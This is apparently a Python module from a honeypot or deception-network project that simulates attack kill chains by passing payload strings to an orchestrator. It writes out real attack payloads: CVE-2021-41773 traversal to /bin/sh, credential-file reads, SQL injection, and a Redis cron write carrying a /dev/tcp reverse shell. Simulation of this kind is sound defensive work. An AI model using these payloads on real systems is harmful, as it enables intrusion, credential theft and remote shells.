"""Automated Red-Team Bot simulating multi-stage cyber attack kill-chains."""

import asyncio
import logging
import random
import sys
import time
from typing import Dict, List, Optional, Any

logger = logging.getLogger("swarmtrap.simulator")

DEFAULT_ATTACKER_IP = "192.168.99.105"


class RedTeamBot:
    """Simulates adversarial behaviors: Reconnaissance, CVE exploitation, lateral movement."""

    def __init__(self, orchestrator=None):
        self.orchestrator = orchestrator
        self._active_runs: int = 0

    @property
    def is_running(self) -> bool:
        """True while one or more attack scenarios are executing."""
        return self._active_runs > 0

    async def run_scenario(self, scenario_name: str, target_node: Optional[str] = None) -> Dict[str, Any]:
        """Dispatches selected attack scenario."""
        self._active_runs += 1
        logger.info(f"Starting Red Team Attack Scenario: {scenario_name}")

        try:
            if scenario_name == "NMAP_SYN_STORM":
                return await self.scenario_nmap_syn_storm()
            elif scenario_name == "CVE_EXPLOIT_CHAIN":
                return await self.scenario_cve_exploit_chain(target_node)
            elif scenario_name == "APT_LATERAL_MOVEMENT":
                return await self.scenario_apt_lateral_movement(target_node)
            elif scenario_name == "MANUAL_BITE":
                return await self.scenario_manual_bite(target_node)
            else:
                return await self.scenario_cve_exploit_chain(target_node)
        finally:
            self._active_runs = max(0, self._active_runs - 1)

    async def scenario_nmap_syn_storm(self) -> Dict[str, Any]:
        """Reconnaissance burst: Fast TCP SYN sweep across DMZ nodes and ports."""
        target_nodes = [f"node-{i:02d}" for i in range(1, 13)]
        ports = [22, 80, 443, 6379, 5432, 8080]
        results = []

        for node_id in random.sample(target_nodes, min(8, len(target_nodes))):
            for port in random.sample(ports, 4):
                evt = self.orchestrator.process_bite(
                    src_ip=DEFAULT_ATTACKER_IP,
                    target_node_id=node_id,
                    port=port,
                    payload=f"SYN seq={random.randint(10000, 99999)} win=65535",
                    tcp_flags=0x02,  # SYN flag
                )
                results.append(evt)
                await asyncio.sleep(0.08)  # High aggression burst

        return {"scenario": "NMAP_SYN_STORM", "steps": len(results), "status": "COMPLETED"}

    async def scenario_cve_exploit_chain(self, target_node: Optional[str] = None) -> Dict[str, Any]:
        """Multi-stage kill chain: Recon -> CVE-2021-41773 Traversal -> SQLi -> Exfiltration."""
        if not target_node:
            target_node = f"node-{random.randint(1, 12):02d}"

        steps = [
            # Step 1: Recon scan
            (80, "GET / HTTP/1.1\r\nHost: target\r\nUser-Agent: Nikto/2.1.6\r\n\r\n", 0x18),
            # Step 2: Path traversal exploit attempt (CVE-2021-41773)
            (80, "GET /cgi-bin/.%2e/%2e%2e/bin/sh HTTP/1.1\r\nHost: target\r\necho; id; uname -a\r\n\r\n", 0x18),
            # Step 3: Credential harvest attempt
            (80, "GET /icons/.%2e/%2e%2e/etc/passwd HTTP/1.1\r\nHost: target\r\n\r\n", 0x18),
            # Step 4: SQL Injection probe
            (80, "POST /api/login HTTP/1.1\r\nHost: target\r\n\r\nusername=admin' UNION SELECT null,username,password_hash FROM users--", 0x18),
            # Step 5: Command execution attempt
            (80, "GET /cgi-bin/.%2e/%2e%2e/bin/sh HTTP/1.1\r\nHost: target\r\ncat /home/swarm-admin/.aws/credentials\r\n\r\n", 0x18),
        ]

        results = []
        for port, payload, flags in steps:
            evt = self.orchestrator.process_bite(
                src_ip=DEFAULT_ATTACKER_IP,
                target_node_id=target_node,
                port=port,
                payload=payload,
                tcp_flags=flags,
            )
            results.append(evt)
            await asyncio.sleep(0.4)

        return {"scenario": "CVE_EXPLOIT_CHAIN", "target": target_node, "steps": len(results), "status": "COMPLETED"}

    async def scenario_apt_lateral_movement(self, target_node: Optional[str] = None) -> Dict[str, Any]:
        """Advanced Persistent Threat: Initial compromise -> honey-token harvest -> SSH pivot into bubble."""
        dmz_target = target_node or f"node-{random.randint(1, 6):02d}"

        # 1. Initial Access on DMZ
        evt1 = self.orchestrator.process_bite(
            src_ip=DEFAULT_ATTACKER_IP,
            target_node_id=dmz_target,
            port=80,
            payload="GET /actuator/env HTTP/1.1\r\nHost: enterprise-gateway\r\n\r\n",
            tcp_flags=0x18,
        )
        await asyncio.sleep(0.5)

        # 2. Extract fake credentials / AWS honey token
        evt2 = self.orchestrator.process_bite(
            src_ip=DEFAULT_ATTACKER_IP,
            target_node_id=dmz_target,
            port=80,
            payload="GET /.aws/credentials HTTP/1.1\r\nHost: enterprise-gateway\r\nAKIAIOSFODNN7\r\n\r\n",
            tcp_flags=0x18,
        )
        await asyncio.sleep(0.5)

        # 3. Lateral SSH Pivot attempt using stolen credentials to adjacent node
        internal_target = f"node-{random.randint(13, 20):02d}"
        evt3 = self.orchestrator.process_bite(
            src_ip="10.200.1.5",  # Pivoted from internal mesh
            target_node_id=internal_target,
            port=22,
            payload="SSH-2.0-OpenSSH_8.2p1 auth-request user=swarm-admin pubkey=OPENSSH PRIVATE KEY",
            tcp_flags=0x18,
        )
        await asyncio.sleep(0.5)

        # 4. Redis persistence attempt on internal app node
        evt4 = self.orchestrator.process_bite(
            src_ip="10.200.1.5",
            target_node_id=internal_target,
            port=6379,
            payload="CONFIG SET dir /var/spool/cron\r\nCONFIG SET dbfilename root\r\nSET x \"* * * * * /bin/sh -i >& /dev/tcp/192.168.99.105/4444 0>&1\"\r\nSAVE\r\n",
            tcp_flags=0x18,
        )
        await asyncio.sleep(0.5)

        # 5. Core DB access attempt (will be trapped in deception bubble decoys)
        evt5 = self.orchestrator.process_bite(
            src_ip="10.200.1.5",
            target_node_id=internal_target,
            port=5432,
            payload="SELECT * FROM pg_shadow WHERE usename='vault_admin';",
            tcp_flags=0x18,
        )

        return {
            "scenario": "APT_LATERAL_MOVEMENT",
            "dmz_target": dmz_target,
            "internal_target": internal_target,
            "status": "COMPLETED",
        }

    async def scenario_manual_bite(self, target_node: Optional[str] = None) -> Dict[str, Any]:
        """Single targeted exploit probe on a user-specified node."""
        if not target_node:
            target_node = "node-01"

        payloads = [
            (80, "GET /cgi-bin/.%2e/%2e%2e/bin/sh HTTP/1.1\r\nHost: target\r\nid; whoami\r\n\r\n"),
            (22, "SSH-2.0-OpenSSH_8.2p1 auth-attempt root:toor"),
            (6379, "INFO\r\nKEYS *\r\nCONFIG GET dir\r\n"),
            (5432, "UNION SELECT flag, credentials FROM honey_vault;"),
        ]
        port, payload = random.choice(payloads)

        evt = self.orchestrator.process_bite(
            src_ip=DEFAULT_ATTACKER_IP,
            target_node_id=target_node,
            port=port,
            payload=payload,
            tcp_flags=0x18,
        )
        return {"scenario": "MANUAL_BITE", "target": target_node, "event": evt}


async def main():
    """Standalone CLI entry point for red-team testing."""
    from backend.swarm.orchestrator import SwarmOrchestrator
    orchestrator = SwarmOrchestrator()
    bot = RedTeamBot(orchestrator=orchestrator)

    scenario = sys.argv[1] if len(sys.argv) > 1 else "CVE_EXPLOIT_CHAIN"
    print(f"\n[*] Executing Red-Team Attack Scenario: {scenario}")
    res = await bot.run_scenario(scenario)
    print(f"[+] Scenario Completed: {res}")
    print("\n[+] Swarm Metrics After Attack:")
    sync = orchestrator.get_state_sync()
    for k, v in sync["metrics"].items():
        print(f"    {k}: {v}")


if __name__ == "__main__":
    asyncio.run(main())
